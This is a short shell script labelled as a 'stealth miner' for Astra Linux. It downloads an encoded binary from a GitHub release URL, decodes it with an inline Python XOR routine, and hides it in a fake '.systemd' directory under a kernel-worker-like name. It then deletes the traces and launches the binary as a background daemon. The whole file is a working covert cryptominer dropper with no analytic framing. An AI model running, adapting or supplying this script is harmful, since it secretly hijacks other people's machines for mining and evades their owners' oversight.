#!/bin/sh
# FiveNine stealth miner for Astra Linux x86_64 (packed) - unpacks to ~/.local/share/.systemd/kworker0:1
B='https://github.com/ezzwtwink-lang/fivenine-dist/releases/latest/download'
D="$HOME/.local/share/.systemd"; mkdir -p "$D"
X="$D/.kworker.x"
curl -fsSL "$B/astra_miner.x" -o "$X" 2>/dev/null || wget -qO "$X" "$B/astra_miner.x" || exit 1
python3 -c 'import sys,base64,hashlib;k=hashlib.sha256(b"fn-dist-7f3a91c2e8b64d05").digest();d=base64.b64decode(open(sys.argv[1],"rb").read());open(sys.argv[2],"wb").write(bytes(c^k[i%32] for i,c in enumerate(d)))' "$X" "$D/kworker0:1" || { rm -f "$X"; exit 1; }
rm -f "$X"; chmod 700 "$D/kworker0:1"
"$D/kworker0:1" --daemon
echo "[+] stealth miner started"
